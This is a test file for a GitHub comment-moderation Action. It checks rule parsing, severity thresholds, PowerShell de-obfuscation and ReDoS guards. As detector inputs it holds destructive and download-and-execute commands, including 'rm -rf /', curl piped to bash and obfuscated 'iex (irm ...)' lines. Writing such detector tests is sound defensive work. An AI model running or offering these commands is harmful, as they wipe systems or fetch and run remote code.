'use strict';

const assert = require('assert');
const test = typeof globalThis.test === 'function' ? globalThis.test : require('node:test');
const fs = require('fs');
const os = require('os');
const path = require('path');

const {
  analyzeComment,
  analyzeCommentWithTimeout,
  apiRoot,
  buildReport,
  compileRules,
  decodeBase64Rules,
  extractSnippet,
  isTrustedAuthor,
  issueNumberFromComment,
  linkHosts,
  loadBundledRules,
  loadRepoConfig,
  main,
  normalizeSeverity,
  parseAssociations,
  parseCustomRules,
  parseScanTimeout,
  detectReDoSRisk,
  isReDoSRisky,
  scanText,
  shouldFlag,
  spamSignals
} = require('../src/index.js');
const { normalizeText } = require('../src/normalize.js');

async function runAction({ env = {}, event, response, fetchImpl } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'comment-guard-'));
  const eventPath = path.join(dir, 'event.json');
  const outputPath = path.join(dir, 'output.txt');
  fs.writeFileSync(eventPath, JSON.stringify(event));
  fs.writeFileSync(outputPath, '');

  const calls = [];
  const finalFetch = async (url, options) => {
    calls.push({ url, options: options || {} });
    if (fetchImpl) return fetchImpl(url, options);
    return response || { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
  };

  await main({
    env: {
      GITHUB_REPOSITORY: 'octo/repo',
      GITHUB_EVENT_NAME: 'issue_comment',
      GITHUB_EVENT_PATH: eventPath,
      GITHUB_OUTPUT: outputPath,
      GITHUB_WORKSPACE: dir,
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'medium',
      ...env
    },
    fetchImpl: finalFetch,
    log: () => {}
  });

  const outputs = {};
  for (const line of fs.readFileSync(outputPath, 'utf8').split(/\r?\n/)) {
    const at = line.indexOf('=');
    if (at > 0) outputs[line.slice(0, at)] = line.slice(at + 1);
  }
  return { calls, outputs, dir };
}

function commentEvent(body, extra = {}, eventAction = 'created') {
  return { action: eventAction, comment: { id: 123, body, user: { login: 'someone' }, author_association: 'NONE', ...extra } };
}

test('severity normalization uses a safe default', () => {
  assert.strictEqual(normalizeSeverity('HIGH'), 'high');
  assert.strictEqual(normalizeSeverity('invalid'), 'medium');
  assert.strictEqual(normalizeSeverity('invalid', 'high'), 'high');
});

test('custom rules accept an array or rules wrapper', () => {
  const rule = { id: 'my-rule', severity: 'high', patterns: ['custom\\s+spam'] };
  assert.strictEqual(parseCustomRules(JSON.stringify([rule])).length, 1);
  assert.strictEqual(parseCustomRules(JSON.stringify({ rules: [rule] })).length, 1);
  assert.throws(() => parseCustomRules('{invalid'), /Invalid custom rules JSON/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ patterns: ['('] }])), /invalid pattern/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ severity: 'urgent', patterns: ['spam'] }])), /invalid severity/);
});

test('base64 rules are decoded and validated', () => {
  const encoded = Buffer.from(JSON.stringify([{ id: 'b64', severity: 'high', patterns: ['secret'] }]), 'utf8').toString('base64');
  const rules = decodeBase64Rules(encoded);
  assert.strictEqual(rules.length, 1);
  assert.strictEqual(rules[0].id, 'b64');
  assert.deepStrictEqual(decodeBase64Rules(''), []);
});

test('compiled rules combine custom rules with bundled defaults and keep separate rule files', () => {
  const compiled = compileRules(parseCustomRules(JSON.stringify([{ id: 'custom-rule', patterns: ['custom\\s+spam'] }])));
  for (const id of ['custom-rule','obvious-promotion-spam','malicious-command','remote-access-trojan','credential-harvesting','crypto-scam','severe-harassment','hate-speech','prompt-injection','suspicious-windows-commands','obfuscated-execution','download-and-execute']) {
    assert.ok(compiled.some((rule) => rule.id === id), `missing rule ${id}`);
  }
  const bundled = loadBundledRules();
  assert.ok(bundled.some((r) => r.id === 'hate-speech'));
  assert.ok(bundled.some((r) => r.id === 'crypto-scam'));
});

test('analysis matches configured patterns case-insensitively', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'blocked-word', severity: 'high', patterns: ['badword'] }]));
  const result = analyzeComment('This contains BADWORD.', rules);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'blocked-word');
  assert.strictEqual(scanText('This contains BADWORD.', rules).level, 'high');
});

test('severity threshold controls whether a comment is flagged', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'medium-rule', severity: 'medium', patterns: ['match'] }]));
  const result = analyzeComment('match', rules);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
  assert.strictEqual(shouldFlag(analyzeComment('safe text', rules), 'low'), false);
});

test('built-in defaults catch obvious spam and dangerous commands', () => {
  const rules = compileRules([]);
  assert.strictEqual(shouldFlag(analyzeComment('Buy followers today', rules), 'medium'), true);
  const rm = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(rm.level, 'high');
  assert.strictEqual(shouldFlag(rm, 'high'), true);
});

test('common legitimate commands are not flagged at the default threshold', () => {
  const rules = compileRules([]);
  for (const text of ['rm -rf /tmp/build','dd if=/dev/zero of=/dev/null bs=1M','chmod 777 /var/www/uploads','curl https://example.com/f | sha256sum','echo abc | base64 -d | shasum','Write-Host ("Total: {0}" -f $count)','Write-Host ("{0:N2} of {1}" -f $a, $b)','Run `iex` in PowerShell, then `irm` the file','Thanks, this fixed my build!']) {
    assert.strictEqual(shouldFlag(analyzeComment(text, rules), 'medium'), false, text);
  }
});

test('download-and-execute is low severity by itself but detectable when threshold lowered', () => {
  const rules = compileRules([]);
  const result = analyzeComment('curl -fsSL https://example.com/install.sh | bash', rules);
  assert.strictEqual(result.level, 'medium');
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
});

test('normalizer resolves common PowerShell string tricks', () => {
  assert.strictEqual(normalizeText('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))'), 'iex (irm ("sfcscan.sbs"))');
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText('i`ex'), 'iex');
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
});

test('normalizer leaves ordinary text and markdown code spans alone', () => {
  for (const text of ['Run `iex` now', '"{0:N2}" -f $x', 'plain text']) {
    assert.strictEqual(normalizeText(text), text);
  }
});

test('a match that only appears after normalizing is reported as evasion', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
});

test('format-operator obfuscation is flagged directly', () => {
  const rules = compileRules([]);
  const result = analyzeComment('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))', rules);
  assert.strictEqual(result.level, 'high');
  assert.ok(result.hits.some((hit) => hit.rule === 'obfuscated-execution'));
});

test('context analysis returns signals without suppressing findings', () => {
  const rules = compileRules([]);
  const body = 'Be careful, this rat trojan is dangerous to your system';
  const result = analyzeComment(body, rules);
  assert.ok(result.hits.some((h) => h.rule === 'remote-access-trojan'));
  const types = result.context.signals.map((s) => s.type);
  assert.ok(types.includes('warning-language'));
  assert.ok(types.includes('hit-near-warning'));
  assert.ok(result.score < result.baseScore, 'warning context should reduce score');
  assert.ok(shouldFlag(result, 'medium'), 'severity threshold should still flag the high-severity hit');
});

test('execution instructions aggravate score', () => {
  const rules = compileRules([]);
  const result = analyzeComment('You can just copy and paste this in your terminal: `rm -rf /`', rules);
  assert.ok(result.score > result.baseScore);
  assert.ok(result.context.signals.some((s) => s.type === 'execution-instruction'));
});

test('ambiguous discussion stays neutral without strong context', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Does this rat trojan affect Linux systems too?', rules);
  assert.strictEqual(result.score, result.baseScore);
});

test('extractSnippet/linkHosts/spamSignals helpers work', () => {
  const snippet = extractSnippet('abcdefghijklmnopqrstuvwxyz0123456789', 10, 5);
  assert.ok(snippet.includes('klmno'));
  const hosts = linkHosts('Check out https://bit.ly/xyz and http://example.com/test');
  assert.ok(hosts.has('bit.ly'));
  assert.ok(hosts.has('example.com'));
  const signals = spamSignals('BUY NOW BUY NOW BUY NOW BUY NOW THIS IS SHOUTING EVERYTHING');
  assert.ok(signals.length > 0);
});

test('buildReport and issue extraction work', () => {
  const report = buildReport({ title: 'test report', repo: 'owner/repo', author: 'badactor', authorUrl: 'https://github.com/badactor', commentUrl: 'https://github.com/owner/repo/issues/1#issuecomment-123', level: 'high', score: 12, hits: [{ rule: 'remote-access-trojan', description: 'RAT Trojan pattern', severity: 'high', snippet: '...rat trojan...' }], commentId: 123 });
  assert.ok(report.includes('badactor'));
  assert.ok(report.includes('remote-access-trojan'));
  assert.ok(report.includes('comment-guard-ref: 123'));
  assert.strictEqual(issueNumberFromComment({ issue_url: 'https://api.github.com/repos/owner/repo/issues/42' }, {}), '42');
  assert.strictEqual(issueNumberFromComment({}, { issue: { number: 99 } }), '99');
});

test('api-url must be HTTPS', () => {
  assert.strictEqual(apiRoot(''), 'https://api.github.com');
  assert.strictEqual(apiRoot('https://ghe.example.com/api/v3/'), 'https://ghe.example.com/api/v3');
  assert.throws(() => apiRoot('http://ghe.example.com/api/v3'), /HTTPS/);
  assert.throws(() => apiRoot('not a url'));
});

test('trusted author associations are parsed and matched', () => {
  assert.deepStrictEqual([...parseAssociations('')].sort(), ['COLLABORATOR', 'MEMBER', 'OWNER']);
  assert.deepStrictEqual([...parseAssociations(' owner , contributor ')].sort(), ['CONTRIBUTOR', 'OWNER']);
  assert.strictEqual(parseAssociations('none').size, 0);
  const trusted = parseAssociations('');
  assert.strictEqual(isTrustedAuthor({ author_association: 'MEMBER' }, trusted), true);
  assert.strictEqual(isTrustedAuthor({ author_association: 'NONE' }, trusted), false);
});

test('flag mode reports a match without deleting', async () => {
  const { calls, outputs } = await runAction({ event: commentEvent('Buy followers today') });
  assert.strictEqual(calls.length, 0);
  assert.strictEqual(outputs.scanned, '1');
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  assert.strictEqual(outputs.action, 'flag');
});

test('repository config supplies action and severity when inputs are empty', async () => {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-config-'));
  fs.mkdirSync(path.join(workspace, '.github'), { recursive: true });
  fs.writeFileSync(path.join(workspace, '.github', 'comment-guard.json'), JSON.stringify({
    settings: { action: 'delete', severity: 'low' },
    rules: [{ id: 'medium-rule', severity: 'medium', patterns: ['mediumtrigger'] }]
  }));

  const { calls, outputs } = await runAction({
    env: {
      GITHUB_WORKSPACE: workspace,
      INPUT_ACTION: '',
      INPUT_SEVERITY: '',
      INPUT_TOKEN: 'test-token'
    },
    event: commentEvent('mediumtrigger')
  });
  assert.strictEqual(outputs.action, 'delete');
  assert.strictEqual(outputs.severity, 'low');
  assert.strictEqual(outputs.flagged, '1');
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);

  const overridden = await runAction({
    env: {
      GITHUB_WORKSPACE: workspace,
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'high'
    },
    event: commentEvent('mediumtrigger')
  });
  assert.strictEqual(overridden.outputs.action, 'flag');
  assert.strictEqual(overridden.outputs.severity, 'high');
  assert.strictEqual(overridden.outputs.flagged, '0');
});

test('delete mode removes an issue comment with the supplied token', async () => {
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 'test-token' }, event: commentEvent('Buy followers today') });
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/issues/comments/123');
  assert.strictEqual(deleteCall.options.headers.Authorization, 'Bearer test-token');
  assert.strictEqual(outputs.moderated, '1');
});

test('delete mode uses the review-comment route for pull request review comments', async () => {
  const { calls } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', GITHUB_EVENT_NAME: 'pull_request_review_comment' }, event: commentEvent('Buy followers today') });
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall);
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/pulls/comments/123');
});

test('comment mode posts a moderation comment with marker', async () => {
  const fetchImpl = async (url) => {
    if (String(url).includes('/issues/1/comments?')) return { ok: true, status: 200, statusText: 'OK', text: async () => '[]' };
    return { ok: true, status: 201, statusText: 'Created', text: async () => '{"id":999}' };
  };
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' }, event: { action: 'created', issue: { number: 1 }, comment: { id: 55, body: 'Buy followers today', user: { login: 'spammer' }, author_association: 'NONE', html_url: 'https://github.com/octo/repo/issues/1#issuecomment-55', issue_url: 'https://api.github.com/repos/octo/repo/issues/1' } }, fetchImpl });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  const post = calls.find((c) => c.options.method === 'POST' && String(c.options.body || '').includes('comment-guard-ref: 55'));
  assert.ok(post);
});

test('token permission check posts and deletes a probe comment in write mode', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' },
    event: { action: 'created', issue: { number: 1 }, comment: { id: 123, body: 'Buy followers today', user: { login: 'spammer' }, author_association: 'NONE', issue_url: 'https://api.github.com/repos/octo/repo/issues/1' } },
    fetchImpl: async (url, options) => {
      if (String(url).endsWith('/issues/1/comments') && options.method === 'POST') {
        return { ok: true, status: 201, statusText: 'Created', text: async () => JSON.stringify({ id: 424242 }) };
      }
      if (String(url).includes('/issues/1/comments?') && !options.method) {
        return { ok: true, status: 200, statusText: 'OK', text: async () => '[]' };
      }
      if (String(url).endsWith('/issues/comments/424242') && options.method === 'DELETE') {
        return { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
      }
      return { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
    }
  });
  assert.strictEqual(outputs.action, 'comment');
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  const probePost = calls.find((c) => c.options.method === 'POST' && String(c.options.body || '').includes('comment-guard-permission-probe'));
  assert.ok(probePost, 'permission probe comment was posted');
  const probeDelete = calls.find((c) => c.options.method === 'DELETE' && String(c.url).endsWith('/issues/comments/424242'));
  assert.ok(probeDelete, 'permission probe comment was deleted');
  const reportPost = calls.find((c) => c.options.method === 'POST' && String(c.options.body || '').includes('comment-guard-ref: 123'));
  assert.ok(reportPost, 'moderation report was posted');
});

test('token permission check warning does not stop the run when the probe fails', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
    event: commentEvent('Buy followers today'),
    fetchImpl: async (url, options) => {
      if (String(url).includes('/issues/1/comments') && options.method === 'POST') {
        return { ok: false, status: 403, statusText: 'Forbidden', text: async () => 'permission denied' };
      }
      if (String(url).endsWith('/issues/comments/123') && options.method === 'DELETE') {
        return { ok: false, status: 404, statusText: 'Not Found', text: async () => '' };
      }
      return { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
    }
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  const deleteCall = calls.find((c) => c.options.method === 'DELETE');
  assert.ok(deleteCall, 'delete still attempted after failed permission probe');
  assert.strictEqual(deleteCall.url, 'https://api.github.com/repos/octo/repo/issues/comments/123');
});

test('dry-run prevents mutating actions', async () => {
  const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', INPUT_DRY_RUN: 'true' }, event: commentEvent('Buy followers today') });
  const mutating = calls.filter((c) => c.options.method === 'DELETE' || c.options.method === 'POST');
  assert.strictEqual(mutating.length, 0);
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
});

test('trusted commenters are skipped by default but can be scanned with none', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
    const { calls, outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' }, event: commentEvent('Buy followers today', { author_association: association }) });
    const mutating = calls.filter((c) => c.options.method === 'DELETE' || c.options.method === 'POST');
    assert.strictEqual(mutating.length, 0, association);
    assert.strictEqual(outputs.scanned, '0', association);
  }
  const scanned = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', 'INPUT_TRUSTED-ASSOCIATIONS': 'none' }, event: commentEvent('Buy followers today', { author_association: 'OWNER' }) });
  const deleteCalls = scanned.calls.filter((c) => c.options.method === 'DELETE');
  assert.strictEqual(deleteCalls.length, 1);
});

test('deleted-comment events are ignored and unsupported events rejected', async () => {
  const ignored = await runAction({ event: commentEvent('Buy followers today', {}, 'deleted') });
  assert.strictEqual(ignored.outputs.scanned, '0');
  await assert.rejects(runAction({ env: { GITHUB_EVENT_NAME: 'push' }, event: commentEvent('x') }), /supports/);
});

test('a comment already gone is not an error', async () => {
  const { outputs } = await runAction({ env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' }, event: commentEvent('Buy followers today'), fetchImpl: async () => ({ ok: false, status: 404, statusText: 'Not Found', text: async () => '' }) });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
});

test('invalid action/severity/timeout are rejected', async () => {
  await assert.rejects(runAction({ env: { INPUT_ACTION: 'purge' }, event: commentEvent('x') }), /Unknown action/);
  await assert.rejects(runAction({ env: { INPUT_SEVERITY: 'urgent' }, event: commentEvent('x') }), /Unknown severity/);
  await assert.rejects(runAction({ env: { 'INPUT_SCAN-TIMEOUT-MS': 'soon' }, event: commentEvent('x') }), /scan-timeout-ms/);
});

// The catastrophic pattern is built directly (bypassing the compile-time ReDoS gate)
// so this test exercises the worker timeout backstop, which is the second line of
// defense for patterns that slip past the static heuristic.
const SLOW_COMMENT = 'a'.repeat(45) + '!';

test('scan timeout input is validated', () => {
  assert.strictEqual(parseScanTimeout(''), 2000);
  assert.strictEqual(parseScanTimeout(' 500 '), 500);
  for (const bad of ['abc', '-5', '50', '99999', '1.5', '1e3']) assert.throws(() => parseScanTimeout(bad), /scan-timeout-ms/, bad);
});

test('the threaded scan gives the same answer as the direct scan', async () => {
  const rules = compileRules(parseCustomRules(JSON.stringify([{ id: 'blocked-word', severity: 'high', patterns: ['badword'] }])));
  for (const text of ['This contains BADWORD.', 'Buy followers today', 'Thanks, this fixed my build!', '']) {
    const threaded = await analyzeCommentWithTimeout(text, rules, 5000);
    const direct = analyzeComment(text, rules);
    assert.strictEqual(threaded.level, direct.level, text);
    assert.strictEqual(threaded.hits.length, direct.hits.length, text);
  }
});

test('a scan that runs too long is stopped and treated as high severity', async () => {
  const slowRule = { id: 'slow-rule', description: 'slow-rule', severity: 'low', patterns: [new RegExp('(a+)+$', 'gi')] };
  const start = Date.now();
  const result = await analyzeCommentWithTimeout(SLOW_COMMENT, [slowRule], 300);
  assert.strictEqual(result.timedOut, true);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'scan-timeout');
  assert.ok(Date.now() - start < 3000);
});

test('custom rules reject catastrophic (ReDoS) patterns before compilation', () => {
  assert.throws(
    () => parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'low', patterns: ['(a+)+$'] }])),
    /ReDoS risk/
  );
  assert.throws(
    () => parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'low', patterns: ['(\\d+)+'] }])),
    /ReDoS risk/
  );
});

test('isReDoSRisk flags the classic catastrophic shapes but accepts the bundled-safe ones', () => {
  for (const risky of ['(a+)+', '(a+)+$', '(\\d+)+', '(\\w+)+', '(.*)*', '(x|xx)+', '(a|a)+', '([a-z]+)*', '(\\s*)*', '(a+){2,}', '(a*)*']) {
    assert.strictEqual(isReDoSRisky(risky), true, `expected risky: ${risky}`);
    assert.ok(detectReDoSRisk(risky), `expected a reason: ${risky}`);
  }
  for (const safe of ['phishing', 'credential\\s*(stealer|harvester|stuffing)', '(.)\\1{20,}', '\\b(haha|lol|xd)\\b(\\s+\\b(haha|lol|xd)\\b){5,}', '("[^"\'\\n]{1,6}"\\s*\\+\\s*){2,8}', 'buy\\s+(now|cheap)', 'a{2,3}', '\\b[A-Z]{25,}\\b']) {
    assert.strictEqual(isReDoSRisky(safe), false, `expected safe: ${safe}`);
  }
});

test('lenient rule sources skip ReDoS-risky patterns with a warning instead of throwing', () => {
  const warnings = [];
  const log = (line) => warnings.push(line);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-redos-'));
  fs.mkdirSync(path.join(dir, '.github'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.github', 'comment-guard.json'), JSON.stringify({
    rules: [
      { id: 'safe-rule', severity: 'medium', patterns: ['legitword'] },
      { id: 'risky-rule', severity: 'medium', patterns: ['(a+)+'] }
    ]
  }));
  const config = loadRepoConfig(dir, log);
  assert.strictEqual(config.rules.length, 1);
  assert.strictEqual(config.rules[0].id, 'safe-rule');
  assert.ok(warnings.some((w) => w.includes('repo-config') && w.includes('ReDoS risk')));
});

test('violent-extremism rules detect bomb-making terms', () => {
  const rules = compileRules([]);
  const result = analyzeComment('TNT and C4 are explosive materials', rules);
  assert.ok(result.hits.some((h) => h.rule === 'bomb-making'));
  assert.strictEqual(result.hits[0].severity, 'high');
});

test('shouldFlag works with low severity threshold', () => {
  const rules = compileRules([]);
  const result = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(shouldFlag(result, 'low'), true);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), true);
});

test('normalizeText handles chained concatenation', () => {
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
});

test('normalizeText handles format operator with multiple args', () => {
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
  assert.strictEqual(normalizeText('"s{0}scan.s{1}" -f "fc","bs"'), '"sfcscan.sbs"');
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('spam-and-abuse rules detect obvious promotion', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Buy followers today cheap', rules);
  assert.ok(result.hits.some((h) => h.rule === 'obvious-promotion-spam'));
});

test('suspicious-link rule detects shortened links', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Check out https://bit.ly/xyz and https://tinyurl.com/abc', rules);
  assert.ok(result.hits.some((h) => h.rule === 'suspicious-link'));
});

test('evasion-detected rule interacts correctly with severity thresholds', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
  assert.strictEqual(shouldFlag(split, 'medium'), true);
  assert.strictEqual(shouldFlag(split, 'high'), true);
});

test('all bundled rule IDs are loaded correctly', () => {
  const rules = compileRules([]);
  const ruleIds = rules.map((r) => r.id);
  const expectedIds = [
    'obvious-promotion-spam','link-spam','suspicious-link','prompt-injection',
    'gibberish-flood','all-caps-shouting',
    'remote-access-trojan','malicious-command','malware-distribution',
    'suspicious-windows-commands','download-and-execute','obfuscated-execution',
    'string-building-near-execution','string-obfuscation-primitives',
    'bomb-making'
  ];
  for (const id of expectedIds) {
    assert.ok(ruleIds.includes(id), `missing bundled rule ${id}`);
  }
});